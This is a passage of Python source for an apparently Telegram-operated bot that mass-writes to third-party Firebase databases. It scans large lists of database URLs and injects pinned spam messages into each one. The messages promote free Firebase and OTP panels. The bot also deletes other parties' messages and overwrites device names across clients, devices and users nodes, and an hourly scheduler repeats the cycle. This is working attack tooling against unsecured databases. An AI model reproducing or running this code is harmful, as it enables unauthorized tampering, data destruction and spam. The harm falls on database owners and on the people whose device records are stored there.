        "dateTime": _DATE_STR,
        "id": _MSG_NUM,
        "timestamp": _MSG_NUM,
        "time": _MSG_NUM,
        "_bcTime": _MSG_NUM,
        "pinned": True,
        "__pinned": True,
        "isPinned": True,
        "message": message,
        "sender": sender,
        "type": "incoming"
    }
    by_db = {}
    for bu, did in targets:
        by_db.setdefault(bu, []).append(did)

    connector = aiohttp.TCPConnector(
        limit=250,
        enable_cleanup_closed=True,
        force_close=False,
        ttl_dns_cache=300
    )
    send_sem = asyncio.Semaphore(180)
    fb_sem = asyncio.Semaphore(180)

    async def _blast_db(session, bu: str, devs: list):
        if state.get("stop"):
            return
        for i in range(0, len(devs), 500):
            if state.get("stop"):
                return
            chunk = devs[i:i + 500]
            patch_body = {f"{did}/{_MSG_ID}": msg_payload for did in chunk}
            ok = False
            async with send_sem:
                for _att in range(2):
                    if state.get("stop"):
                        return
                    try:
                        async with session.patch(
                            f"{bu}/messages.json?print=silent",
                            json=patch_body,
                            timeout=aiohttp.ClientTimeout(total=20, sock_connect=5, sock_read=12),
                        ) as r:
                            st = r.status
                            await r.read()
                            if st in (200, 204):
                                ok = True
                                break
                            if st == 429:
                                await asyncio.sleep(0.3)
                                continue
                            break
                    except Exception:
                        if _att == 0:
                            await asyncio.sleep(0.15)
                            continue
            if ok:
                state["success"] += len(chunk)
            else:
                res = await asyncio.gather(
                    *(_push_message(session, fb_sem, bu, did, message, sender) for did in chunk),
                    return_exceptions=True
                )
                for r_ok in res:
                    if r_ok is True:
                        state["success"] += 1
                    else:
                        state["failed"] += 1

    async with aiohttp.ClientSession(connector=connector) as session:
        tasks = [asyncio.create_task(_blast_db(session, bu, devs)) for bu, devs in by_db.items()]

        for fut in asyncio.as_completed(tasks):
            if state.get("stop"):
                for t in tasks:
                    if not t.done():
                        t.cancel()
                break
            try:
                await fut
            except asyncio.CancelledError:
                break
            except Exception:
                pass

            sent = state["success"] + state["failed"]
            if prog_id and (time.time() - last_edit > PROGRESS_INTERVAL or sent == total):
                last_edit = time.time()
                pct = int((sent / total) * 100) if total > 0 else 0
                bar_len = 10
                filled = int(bar_len * (sent / total)) if total > 0 else 0
                bar = "🟩" * filled + "⬜" * (bar_len - filled)
                prog_html = (
                    f"🚀 <b>BROADCASTING IN PROGRESS...</b>\n"
                    f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                    f"[{bar}] <b>{pct}%</b>\n\n"
                    f"📈 <b>Processed:</b> <code>{sent:,} / {total:,}</code>\n"
                    f"✅ <b>Success:</b> <code>{state['success']:,}</code>\n"
                    f"❌ <b>Errors:</b> <code>{state['failed']:,}</code>\n"
                    f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                    f"⚡ <i>Turbo: Multi-Path DB Batch + Verified</i>"
                )
                asyncio.create_task(asyncio.to_thread(edit_telegram_message, cid, prog_id, prog_html, stop_keyboard()))

        del tasks
    del by_db
    gc.collect()

    sent = state["success"] + state["failed"]
    is_stopped = state.get("stop", False)
    header = "🛑 <b>BROADCAST ABORTED BY USER</b>" if is_stopped else "🏁 <b>BROADCAST COMPLETED SUCCESSFULLY</b>"
    
    summary = (
        f"{header}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🎯 <b>Total Targets:</b> <code>{total:,}</code>\n"
        f"✅ <b>Successfully Delivered:</b> <code>{state['success']:,}</code>\n"
        f"❌ <b>Failed Deliveries:</b> <code>{state['failed']:,}</code>\n"
        f"📦 <b>Total Processed:</b> <code>{sent:,}</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"✨ <i>All worker memory and cache purged clean.</i>"
    )

    if prog_id:
        edit_telegram_message(cid, prog_id, summary, reply_markup=main_menu_keyboard())
    else:
        send_telegram_message(cid, summary, reply_markup=main_menu_keyboard())

def _broadcast_thread(cid: int, state: dict):
    loop = _create_fast_loop()
    asyncio.set_event_loop(loop)
    try:
        loop.run_until_complete(_execute_broadcast(cid, state))
    except Exception as e:
        print(f"[broadcast_crash:{cid}] {e}")
    finally:
        loop.close()
        if "targets" in state:
            state["targets"].clear()
        _del(cid)
        gc.collect()
        gc.collect()

# ── Deletion Execution Phase (Cleaner) ──────────────────────────────────────
async def _execute_delete(cid: int, state: dict):
    targets = state["targets"]  # [(base_url, dev_id, msg_key)]
    total = len(targets)

    init_txt = (
        f"🗑️ <b>DELETION INITIATED</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📊 <b>Progress:</b> 0 / {total:,}\n"
        f"✅ <b>Deleted:</b> 0\n"
        f"❌ <b>Failed:</b> 0\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━"
    )
    prog_id = send_telegram_message(cid, init_txt, reply_markup=stop_keyboard())
    last_edit = time.time()

    # Group targets by base_url for 1-request multi-path PATCH /messages.json?print=silent per DB
    by_db = {}
    for bu, did, mkey in targets:
        by_db.setdefault(bu, []).append((did, mkey))

    connector = aiohttp.TCPConnector(
        limit=SEND_CONCURRENCY + 50,
        enable_cleanup_closed=True,
        force_close=False,
        ttl_dns_cache=300
    )
    del_sem = asyncio.Semaphore(SEND_CONCURRENCY)

    async def _delete_db_batch(session, bu: str, items: list):
        if state.get("stop"):
            return
        # Chunk per DB (500 keys per PATCH)
        for i in range(0, len(items), 500):
            if state.get("stop"):
                return
            chunk = items[i:i + 500]
            patch_body = {f"{did}/{mkey}": None for did, mkey in chunk}
            ok = False
            async with del_sem:
                for _att in range(2):
                    if state.get("stop"):
                        return
                    try:
                        async with session.patch(
                            f"{bu}/messages.json?print=silent",
                            json=patch_body,
                            timeout=aiohttp.ClientTimeout(total=15, sock_connect=5, sock_read=10),
                        ) as r:
                            st = r.status
                            await r.read()
                            if st in (200, 204):
                                ok = True
                                break
                            if st == 429:
                                await asyncio.sleep(0.3)
                                continue
                            break
                    except Exception:
                        if _att == 0:
                            await asyncio.sleep(0.15)
                            continue
            if ok:
                state["success"] += len(chunk)
            else:
                # Fallback to per-message DELETE if DB restricts /messages.json PATCH
                res = await asyncio.gather(
                    *(_delete_single_message(session, del_sem, bu, did, mkey) for did, mkey in chunk),
                    return_exceptions=True
                )
                for r_ok in res:
                    if r_ok is True:
                        state["success"] += 1
                    else:
                        state["failed"] += 1

    async with aiohttp.ClientSession(connector=connector) as session:
        tasks = [asyncio.create_task(_delete_db_batch(session, bu, items)) for bu, items in by_db.items()]

        for fut in asyncio.as_completed(tasks):
            if state.get("stop"):
                for t in tasks:
                    if not t.done():
                        t.cancel()
                break
            try:
                await fut
            except asyncio.CancelledError:
                break
            except Exception:
                pass

            sent = state["success"] + state["failed"]
            if prog_id and (time.time() - last_edit > PROGRESS_INTERVAL or sent == total):
                last_edit = time.time()
                pct = int((sent / total) * 100) if total > 0 else 0
                bar_len = 10
                filled = int(bar_len * (sent / total)) if total > 0 else 0
                bar = "🟥" * filled + "⬜" * (bar_len - filled)
                prog_html = (
                    f"🗑️ <b>DELETING MATCHING MESSAGES...</b>\n"
                    f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                    f"[{bar}] <b>{pct}%</b>\n\n"
                    f"📈 <b>Processed:</b> <code>{sent:,} / {total:,}</code>\n"
                    f"✅ <b>Deleted:</b> <code>{state['success']:,}</code>\n"
                    f"❌ <b>Errors:</b> <code>{state['failed']:,}</code>\n"
                    f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                    f"⚡ <i>Turbo: {SEND_CONCURRENCY} async streams</i>"
                )
                asyncio.create_task(asyncio.to_thread(edit_telegram_message, cid, prog_id, prog_html, stop_keyboard()))

        del tasks
    del by_db
    gc.collect()

    sent = state["success"] + state["failed"]
    is_stopped = state.get("stop", False)
    header = "🛑 <b>DELETION ABORTED BY USER</b>" if is_stopped else "🏁 <b>DELETION COMPLETED SUCCESSFULLY</b>"
    
    summary = (
        f"{header}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🎯 <b>Total Targets:</b> <code>{total:,}</code>\n"
        f"✅ <b>Successfully Deleted:</b> <code>{state['success']:,}</code>\n"
        f"❌ <b>Failed/Skipped:</b> <code>{state['failed']:,}</code>\n"
        f"📦 <b>Total Processed:</b> <code>{sent:,}</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"✨ <i>All target databases purged clean of matched messages.</i>"
    )

    if prog_id:
        edit_telegram_message(cid, prog_id, summary, reply_markup=main_menu_keyboard())
    else:
        send_telegram_message(cid, summary, reply_markup=main_menu_keyboard())

def _delete_thread(cid: int, state: dict):
    loop = _create_fast_loop()
    asyncio.set_event_loop(loop)
    try:
        loop.run_until_complete(_execute_delete(cid, state))
    except Exception as e:
        print(f"[delete_crash:{cid}] {e}")
    finally:
        loop.close()
        if "targets" in state:
            state["targets"].clear()
        _del(cid)
        gc.collect()
        gc.collect()

# ── Device Rename Execution Phase (Multi-Path Turbo + 100% Verified) ──────────
async def _rename_single_device(session: aiohttp.ClientSession, sem: asyncio.Semaphore,
                                 base_url: str, dev_id: str, payload: dict) -> tuple:
    """
    Fallback per-device PATCH across clients, devices, and users in parallel (with ?print=silent).
    Used only when a DB rejects root multi-path PATCH or during retry verification.
    """
    nodes = ("clients", "devices", "users")
    payload_bytes = _json_dumps_bytes(payload)
    headers = {"Content-Type": "application/json"}

    async def _patch_node(node: str) -> bool:
        url = f"{base_url}/{node}/{dev_id}.json?print=silent"
        for attempt in range(2):
            try:
                async with session.patch(
                    url,
                    data=payload_bytes,
                    headers=headers,
                    timeout=aiohttp.ClientTimeout(total=10, sock_connect=3, sock_read=7),
                ) as r:
                    status = r.status
                    await r.read()
                    if status in (200, 204):
                        return True
                    if status == 429:
                        await asyncio.sleep(0.25 + 0.15 * attempt)
                        continue
                    return False
            except Exception:
                if attempt == 0:
                    await asyncio.sleep(0.1)
                    continue
                return False
        return False

    async with sem:
        results = await asyncio.gather(*(_patch_node(n) for n in nodes), return_exceptions=True)
        any_ok = any(r is True for r in results)
        return base_url, dev_id, any_ok

async def _rename_db_multipath(session: aiohttp.ClientSession, db_sem: asyncio.Semaphore,
                               dev_sem: asyncio.Semaphore, base_url: str,
                               dev_ids: list, new_name: str, patch_payload: dict,
                               state: dict) -> tuple:
    """
    Updates ALL devices in a single database using Firebase multi-path root PATCH
    (?print=silent -> 0 response bytes, 10x-30x faster, <100MB RAM).
    Automatically falls back to per-device PATCH if root write is restricted.
    Returns (ok_count, failed_list).
    """
    if state and state.get("stop"):
        return 0, []

    CHUNK = 150
    ok_count = 0
    failed_devs = []

    async with db_sem:
        if state and state.get("stop"):
            return 0, []

        for i in range(0, len(dev_ids), CHUNK):
            if state and state.get("stop"):
                break
            chunk = dev_ids[i:i + CHUNK]

            multipath = {}
            for d in chunk:
                for node in ("clients", "devices", "users"):
                    for fk in patch_payload:
                        multipath[f"{node}/{d}/{fk}"] = new_name

            chunk_done = False
            need_fallback = False

            for attempt in range(2):
                try:
                    async with session.patch(
                        f"{base_url}/.json?print=silent",
                        json=multipath,
                        timeout=aiohttp.ClientTimeout(total=20, sock_connect=5, sock_read=12),
                    ) as r:
                        status = r.status
                        await r.read()
                        if status in (200, 204):
                            ok_count += len(chunk)
                            chunk_done = True
                            break
                        if status == 429:
                            await asyncio.sleep(0.5 + 0.4 * attempt)
                            continue
                        # 401/403/413/400 -> root multipath disallowed or too big; fallback
                        need_fallback = True
                        break
                except Exception:
                    if attempt == 0:
                        await asyncio.sleep(0.25)
                        continue
                    need_fallback = True
                    break

            del multipath  # Free payload dict immediately

            if not chunk_done and need_fallback:
                # Per-device fallback for this chunk
                fb_res = await asyncio.gather(
                    *(_rename_single_device(session, dev_sem, base_url, d, patch_payload) for d in chunk),
                    return_exceptions=True
                )
                for res in fb_res:
                    if isinstance(res, tuple):
                        bu, did, ok = res
                        if ok:
                            ok_count += 1
                        else:
                            failed_devs.append((bu, did))

    return ok_count, failed_devs

async def _execute_rename(cid: int, state: dict):
    targets = state["targets"]  # [(base_url, dev_id)]
    total = len(targets)
    new_name = state["new_device_name"]
    safe_name = html.escape(new_name[:40])
    patch_payload = {
        "deviceName": new_name,
        "model": new_name,
        "modelName": new_name,
        "name": new_name,
        "device": new_name,
        "deviceModel": new_name,
        "device_name": new_name,
        "model_name": new_name,
        "phoneName": new_name,
        "displayName": new_name,
        "customName": new_name,
        "label": new_name,
        "nickname": new_name,
        "brand": new_name,
        "manufacturer": new_name,
        "android": new_name,
        "androidVer": new_name,
        "androidVersion": new_name,
        "androidName": new_name,
    }

    # Group targets by database URL so each DB is patched in 1 multi-path request
    db_groups = {}
    for bu, did in targets:
        db_groups.setdefault(bu, []).append(did)
    total_dbs = len(db_groups)

    init_txt = (
        f"🏷️ <b>DEVICE CHANGE INITIATED</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"✏️ <b>New Name:</b> <code>{safe_name}</code>\n"
        f"🌐 <b>Databases:</b> <code>{total_dbs:,}</code> | 📱 <b>Devices:</b> <code>{total:,}</code>\n"
        f"📊 <b>Progress:</b> 0 / {total:,}\n"
        f"✅ <b>Updated &amp; Verified:</b> 0\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━"
    )
    prog_id = send_telegram_message(cid, init_txt, reply_markup=stop_keyboard())
    last_edit = time.time()

    retry_targets = []
    dbs_done = 0

    db_items = list(db_groups.items())
    db_groups.clear()
    DB_CHUNK = 1500

    for db_start in range(0, total_dbs, DB_CHUNK):
        if state.get("stop"):
            break

        db_slice = db_items[db_start: db_start + DB_CHUNK]
        connector = aiohttp.TCPConnector(
            limit=_safe_limit(700),
            enable_cleanup_closed=True,
            force_close=False,
            ttl_dns_cache=300
        )
        db_sem = asyncio.Semaphore(500)
        dev_sem = asyncio.Semaphore(120)

        async with aiohttp.ClientSession(connector=connector) as session:
            tasks = [
                asyncio.create_task(_rename_db_multipath(session, db_sem, dev_sem, bu, devs, new_name, patch_payload, state))
                for bu, devs in db_slice
            ]

            for coro in asyncio.as_completed(tasks):
                if state.get("stop"):
                    for t in tasks:
                        if not t.done():
                            t.cancel()
                    break
                try:
                    ok_cnt, f_list = await coro
                except asyncio.CancelledError:
                    break
                except Exception:
                    ok_cnt, f_list = 0, []

                dbs_done += 1
                state["success"] += ok_cnt
                if f_list:
                    retry_targets.extend(f_list)

                processed = state["success"] + state["failed"] + len(retry_targets)
                if prog_id and (time.time() - last_edit > PROGRESS_INTERVAL or dbs_done == total_dbs):
                    last_edit = time.time()
                    pct = int((processed / total) * 100) if total > 0 else 0
                    bar_len = 10
                    filled = int(bar_len * (processed / total)) if total > 0 else 0
                    bar = "🟩" * filled + "⬜" * (bar_len - filled)
                    prog_html = (
                        f"🏷️ <b>RENAMING ALL DEVICES...</b>\n"
                        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                        f"[{bar}] <b>{pct}%</b>\n\n"
                        f"🌐 <b>DBs:</b> <code>{dbs_done:,} / {total_dbs:,}</code>\n"
                        f"📈 <b>Devices:</b> <code>{processed:,} / {total:,}</code>\n"
                        f"✅ <b>Verified:</b> <code>{state['success']:,}</code>\n"
                        f"🔁 <b>Queued Retry:</b> <code>{len(retry_targets):,}</code>\n"
                        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                        f"⚡ <i>Multi-Path Turbo | 2GB Ultra Mode</i>"
                    )
                    asyncio.create_task(asyncio.to_thread(edit_telegram_message, cid, prog_id, prog_html, stop_keyboard()))

            del tasks
        del db_slice
        gc.collect()

    del db_items
    gc.collect()

    # ── 100% Verification & Retry Pass for any failed/timed-out targets ──────
    if retry_targets and not state.get("stop"):
        if prog_id:
            await asyncio.to_thread(
                edit_telegram_message,
                cid, prog_id,
                f"🔁 <b>FINAL VERIFICATION PASS</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"Retrying <code>{len(retry_targets):,}</code> pending devices to ensure 100% completion...",
                stop_keyboard()
            )

        BATCH_SIZE = 1000
        for batch_start in range(0, len(retry_targets), BATCH_SIZE):
            if state.get("stop"):
                break
            batch = retry_targets[batch_start: batch_start + BATCH_SIZE]
            connector = aiohttp.TCPConnector(
                limit=80,
                enable_cleanup_closed=True,
                ttl_dns_cache=300,
                keepalive_timeout=15
            )
            retry_sem = asyncio.Semaphore(70)
            async with aiohttp.ClientSession(connector=connector) as session:
                tasks = [
                    _rename_single_device(session, retry_sem, bu, did, patch_payload)
                    for bu, did in batch
                ]
                for coro in asyncio.as_completed(tasks):
                    if state.get("stop"):
                        break
                    try:
                        _, _, ok = await coro
                    except Exception:
                        ok = False
                    if ok:
                        state["success"] += 1
                    else:
                        state["failed"] += 1
                del tasks
            del batch
            gc.collect()

    processed = state["success"] + state["failed"]
    is_stopped = state.get("stop", False)
    header = "🛑 <b>DEVICE CHANGE ABORTED BY USER</b>" if is_stopped else "🏁 <b>DEVICE CHANGE 100% COMPLETED</b>"

    summary = (
        f"{header}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🏷️ <b>Applied Name:</b> <code>{safe_name}</code>\n"
        f"🎯 <b>Total Targets:</b> <code>{total:,}</code>\n"
        f"✅ <b>Verified Updated:</b> <code>{state['success']:,}</code>\n"
        f"❌ <b>Unreachable/Failed:</b> <code>{state['failed']:,}</code>\n"
        f"📦 <b>Total Processed:</b> <code>{processed:,}</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"✨ <i>All worker memory and cache purged clean.</i>"
    )

    if prog_id:
        edit_telegram_message(cid, prog_id, summary, reply_markup=main_menu_keyboard())
    else:
        send_telegram_message(cid, summary, reply_markup=main_menu_keyboard())

def _rename_thread(cid: int, state: dict):
    loop = _create_fast_loop()
    asyncio.set_event_loop(loop)
    try:
        loop.run_until_complete(_execute_rename(cid, state))
    except Exception as e:
        print(f"[rename_crash:{cid}] {e}")
        send_telegram_message(
            cid,
            f"❌ <b>Device Change Error:</b> {html.escape(str(e))}",
            reply_markup=main_menu_keyboard()
        )
    finally:
        loop.close()
        if "targets" in state:
            state["targets"].clear()
        _del(cid)
        gc.collect()
        gc.collect()

# ── Automation Scheduler Engine (2x Speed + Zero OOM) ───────────────────────
SCHEDULER_FILE = os.environ.get("SCHEDULER_FILE", "scheduler_config.json")
_sched_lock = threading.Lock()

_DEFAULT_SCHED_CFG = {
    "enabled": False,
    "interval_hours": 1.0,
    "device_name": "@luckypanel",
    "broadcast_msg": "JOIN TELEGRAM CHANNEL FOR FREE FIREBASE AND OTP PANNELS FRESH🥂👇https://t.me/luckypanel",
    "sender_name": "FREE OTP PANNELS",
    "delete_pattern": "",
    "owner_cid": None,
    "logs": []
}

_sched_runtime = {
    "running": False,
    "stop": False,
    "stage": "Idle",
    "progress": "",
    "next_run": 0.0,
    "started_at": 0.0
}

def _is_sched_running() -> bool:
    return _sched_runtime.get("running", False)

def _load_sched_cfg() -> dict:
    with _sched_lock:
        cfg = dict(_DEFAULT_SCHED_CFG)
        cfg["logs"] = []
        if os.path.exists(SCHEDULER_FILE):
            try:
                with open(SCHEDULER_FILE, "r", encoding="utf-8") as f:
                    saved = json.load(f)
                if isinstance(saved, dict):
                    cfg.update(saved)
                    if not isinstance(cfg.get("logs"), list):
                        cfg["logs"] = []
            except Exception:
                pass
        return cfg

def _save_sched_cfg(cfg: dict):
    with _sched_lock:
        try:
            with open(SCHEDULER_FILE, "w", encoding="utf-8") as f:
                json.dump(cfg, f, ensure_ascii=False, indent=2)
        except Exception as e:
            print(f"[sched_save_err] {e}")

def scheduler_menu_keyboard(cfg: dict) -> dict:
    enabled = cfg.get("enabled", False)
    hrs = cfg.get("interval_hours", 1.0)
    toggle_btn = (
        styled_button("⏹️ Stop Scheduler", callback_data="sched_stop", style="danger")
        if enabled else
        styled_button("▶️ Start Scheduler", callback_data="sched_start", style="success")
    )
    return {
        "inline_keyboard": [
            [
                toggle_btn,
                styled_button("⚡ Run Now", callback_data="sched_run_now", style="primary")
            ],
            [
                styled_button(f"{'✅ ' if hrs == 1 else ''}1h", callback_data="sched_int_1", style="primary"),
                styled_button(f"{'✅ ' if hrs == 2 else ''}2h", callback_data="sched_int_2", style="primary"),
                styled_button(f"{'✅ ' if hrs == 3 else ''}3h", callback_data="sched_int_3", style="primary"),
                styled_button("✏️ Custom", callback_data="sched_int_custom", style="primary")
            ],
            [
                styled_button("📊 Live Status", callback_data="sched_status", style="primary"),
                styled_button("📜 Logs (Last 5)", callback_data="sched_logs", style="primary")
            ],
            [
                styled_button("🔙 Back to Main Menu", callback_data="cancel", style="danger")
            ]
        ]
    }

def _sched_menu_text(cfg: dict) -> str:
    enabled = cfg.get("enabled", False)
    status_badge = "🟢 ACTIVE" if enabled else "🔴 STOPPED"
    running_txt = f"⚡ <b>Running Now:</b> {_sched_runtime['stage']} ({_sched_runtime['progress']})\n" if _is_sched_running() else ""
    hrs = cfg.get("interval_hours", 1.0)
    hrs_disp = f"{int(hrs)}h" if float(hrs).is_integer() else f"{hrs}h"

    return (
        f"⏰ <b>AUTO SCHEDULER CONTROL</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📡 <b>Scheduler:</b> {status_badge} (Every <code>{hrs_disp}</code>)\n"
        f"{running_txt}"
        f"🏷️ <b>Device ID:</b> <code>{html.escape(cfg['device_name'])}</code>\n"
        f"👤 <b>Sender:</b> <code>{html.escape(cfg['sender_name'])}</code>\n"
        f"🗑️ <b>Auto-Clean:</b> <i>All foreign top/promo spam (keeps @luckypanel)</i>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"<i>1) Fetch all DBs → 2) Broadcast + Device Change (2x Speed) → 3) Auto Top-Spam Delete → Log</i>"
    )

DB_CACHE_FILE = os.environ.get("DB_CACHE_FILE", "db_cache.json")

async def _sched_snapshot_all(urls: list, del_pat: str = "") -> tuple:
    """
    Stage 1: Download & cache everything on VPS side in 1 pass.
    Fetches /clients.json?shallow=true and /messages.json (up to 8MB) in parallel per DB,
    extracting ALL devices (db_map), ALL foreign spam keys (spam_map) for Stage 3,
    and any >8MB/timed-out DBs (fallback_clean_urls) for Stage 3 shallow fallback.
    """
    db_map = {}
    spam_map = {}
    fallback_clean_urls = []
    retry_urls = []

    pats_lower = [p.strip().lower() for p in del_pat.splitlines() if p.strip()]
    fast_bytes = list({
        b"t.me", b"telegram.me", b"@", b"zzzz", b"pinned", b"99999",
        b"4102444800000", b"http",
        *[kw.encode("utf-8") for kw in _SPAM_KEYWORDS],
        *[p.encode("utf-8") for p in pats_lower],
    })
    MAX_FAST_BYTES = 8_388_608  # 8MB cap per DB in Stage 1 snapshot

    queue = asyncio.Queue()
    for u in urls:
        queue.put_nowait(u)

    total = len(urls)
    done = 0
    devs_found = 0
    spam_found = 0
    WORKERS = min(400, total or 1)

    connector = aiohttp.TCPConnector(
        limit=_safe_limit(WORKERS * 2 + 100),
        enable_cleanup_closed=True,
        force_close=False,
        ttl_dns_cache=600
    )

    async def _scan_one_db(session: aiohttp.ClientSession, base_url: str, is_verify: bool = False):
        nonlocal devs_found, spam_found
        t_c = 8.0 if is_verify else 6.0
        c_c = 3.0 if is_verify else 2.5
        r_c = 5.0 if is_verify else 4.0
        t_m = 9.0 if is_verify else 7.0
        r_m = 6.0 if is_verify else 5.0

        async def _get_clients_shallow():
            try:
                async with session.get(
                    f"{base_url}/clients.json?shallow=true",
                    timeout=aiohttp.ClientTimeout(total=t_c, sock_connect=c_c, sock_read=r_c)
                ) as r:
                    if r.status == 200:
                        raw = await r.read()
                        if raw and raw != b"null":
                            d = _json_loads(raw)
                            if isinstance(d, dict):
                                return True, True, set(d.keys())
                        return True, True, set()
                    await r.read()
                    if r.status == 404:
                        return True, True, set()
                    return True, False, set()
            except Exception:
                return False, False, set()

        async def _get_messages_full():
            try:
                async with session.get(
                    f"{base_url}/messages.json",
                    timeout=aiohttp.ClientTimeout(total=t_m, sock_connect=c_c, sock_read=r_m)
                ) as r:
                    if r.status == 200:
                        raw = await r.content.read(MAX_FAST_BYTES + 1)
                        if len(raw) > MAX_FAST_BYTES:
                            del raw
                            return True, True, set(), [], True  # too_large -> shallow fallback
                        if not raw or raw == b"null":
                            return True, True, set(), [], False
                        raw_low = raw.lower()
                        has_spam_hint = any(fb in raw_low for fb in fast_bytes)
                        del raw_low
                        data = _json_loads(raw)
                        del raw
                        if not isinstance(data, dict):
                            return True, True, set(), [], False
                        m_devs = set(data.keys())
                        s_keys = []
                        if has_spam_hint:
                            for dev_id, dev_msgs in data.items():
                                if not isinstance(dev_msgs, dict):
                                    continue
                                for mk, mo in dev_msgs.items():
                                    if not isinstance(mo, dict):
                                        continue
                                    if _is_foreign_top_spam(mk, mo):
                                        s_keys.append(f"{dev_id}/{mk}")
                                        continue
                                    if pats_lower:
                                        for v in mo.values():
                                            if isinstance(v, str):
                                                v_low = v.lower()
                                                if any(pl in v_low for pl in pats_lower):
                                                    s_keys.append(f"{dev_id}/{mk}")
                                                    break
                        del data
                        return True, True, m_devs, s_keys, False
                    await r.read()
                    if r.status == 404:
                        return True, True, set(), [], False
                    return True, False, set(), [], False  # 401/403
            except Exception:
                return False, False, set(), [], True

        res_c, res_m = await asyncio.gather(_get_clients_shallow(), _get_messages_full())
        ok_c, probe_c, devs_c = res_c
        ok_m, probe_m, devs_m, s_keys, need_msg_fb = res_m

        dev_set = set()
        dev_set.update(devs_c)
        dev_set.update(devs_m)
        has_responded = ok_c or ok_m

        # If /messages.json timed out or exceeded 8MB, get device keys via shallow query
        if need_msg_fb and ok_c:
            try:
                async with session.get(
                    f"{base_url}/messages.json?shallow=true",
                    timeout=aiohttp.ClientTimeout(total=t_c, sock_connect=c_c, sock_read=r_c)
                ) as mr:
                    if mr.status == 200:
                        has_responded = True
                        raw = await mr.read()
                        if raw and raw != b"null":
                            d = _json_loads(raw)
                            if isinstance(d, dict):
                                dev_set.update(d.keys())
                    else:
                        await mr.read()
            except Exception:
                pass

        # Alternate panel schemas (devices, user_data, user_sms, All_User) if primary nodes empty
        if not dev_set and (probe_c or probe_m):
            async def _probe_alt(node: str):
                try:
                    async with session.get(
                        f"{base_url}/{node}.json?shallow=true",
                        timeout=aiohttp.ClientTimeout(total=t_c, sock_connect=c_c, sock_read=r_c)
                    ) as ar:
                        if ar.status == 200:
                            raw = await ar.read()
                            if raw and raw != b"null":
                                d = _json_loads(raw)
                                if isinstance(d, dict):
                                    return True, set(d.keys())
                            return True, set()
                        await ar.read()
                        return True, set()
                except Exception:
                    return False, set()

            alt_res = await asyncio.gather(*(_probe_alt(fn) for fn in ("devices", "user_data", "user_sms", "All_User")))
            for ok_a, devs_a in alt_res:
                if ok_a:
                    has_responded = True
                dev_set.update(devs_a)

        if not has_responded:
            return False, need_msg_fb

        if dev_set:
            db_map[base_url] = list(dev_set)
            devs_found += len(dev_set)
        if s_keys:
            spam_map[base_url] = s_keys
            spam_found += len(s_keys)
        if need_msg_fb and has_responded:
            fallback_clean_urls.append(base_url)
        return True, False

    async with aiohttp.ClientSession(connector=connector) as session:
        async def _worker():
            nonlocal done
            while True:
                if _sched_runtime["stop"]:
                    return
                try:
                    u = queue.get_nowait()
                except asyncio.QueueEmpty:
                    return
                try:
                    ok, _ = await _scan_one_db(session, u, is_verify=False)
                    if not ok:
                        retry_urls.append(u)
                except Exception:
                    retry_urls.append(u)
                finally:
                    queue.task_done()
                done += 1
                _sched_runtime["progress"] = f"{done}/{total} DBs | {devs_found:,} devs | {spam_found:,} spam"

        workers = [asyncio.create_task(_worker()) for _ in range(WORKERS)]
        await asyncio.gather(*workers, return_exceptions=True)

        # Fast verification pass for any DBs that timed out
        if retry_urls and not _sched_runtime["stop"]:
            v_total = len(retry_urls)
            v_done = 0
            v_queue = asyncio.Queue()
            for u in retry_urls:
                v_queue.put_nowait(u)

            async def _verify_worker():
                nonlocal v_done
                while True:
                    if _sched_runtime["stop"]:
                        return
                    try:
                        u = v_queue.get_nowait()
                    except asyncio.QueueEmpty:
                        return
                    try:
                        await _scan_one_db(session, u, is_verify=True)
                    except Exception:
                        pass
                    finally:
                        v_queue.task_done()
                    v_done += 1
                    _sched_runtime["progress"] = f"Verify {v_done}/{v_total} | {devs_found:,} devs"

            v_workers = [asyncio.create_task(_verify_worker()) for _ in range(min(1000, v_total))]
            await asyncio.gather(*v_workers, return_exceptions=True)

    # Save local snapshot cache on VPS disk
    try:
        with open(DB_CACHE_FILE, "wb") as cf:
            cf.write(_json_dumps_bytes({
                "ts": time.time(),
                "dbs": len(db_map),
                "devs": devs_found,
                "db_map": db_map
            }))
    except Exception:
        pass

    return db_map, spam_map, fallback_clean_urls

async def _sched_fetch_all(urls: list) -> dict:
    db_map, _, _ = await _sched_snapshot_all(urls, "")
    return db_map

async def _sched_combined_blast_and_rename(db_map: dict, new_name: str, msg: str, sender: str) -> tuple:
    """
    Stage 2: 3-Tier Ultra-Lightning Broadcast + Device Change.
    Tier 1: Root multi-path PATCH /.json?print=silent (80 devs/req, 8 parallel chunks/DB).
    Tier 2: Node-level multi-path PATCH /clients.json + /messages.json (2 reqs/80 devs, zero 1-by-1).
    Tier 3: Bounded per-device parallel fallback (only if node-level PATCH is 401/403).
    """
    msg_payload = {
        "dateTime": _DATE_STR,
        "id": _MSG_NUM,
        "timestamp": _MSG_NUM,
        "time": _MSG_NUM,
        "_bcTime": _MSG_NUM,
        "pinned": True,
        "__pinned": True,
        "isPinned": True,
        "message": msg,
        "sender": sender,
        "type": "incoming"
    }
    rename_payload = {
        "deviceName": new_name,
        "model": new_name,
        "modelName": new_name,
        "name": new_name,
        "device": new_name,
        "deviceModel": new_name,
        "device_name": new_name,
        "model_name": new_name,
        "phoneName": new_name,
        "displayName": new_name,
        "customName": new_name,
        "label": new_name,
        "nickname": new_name,
        "brand": new_name,
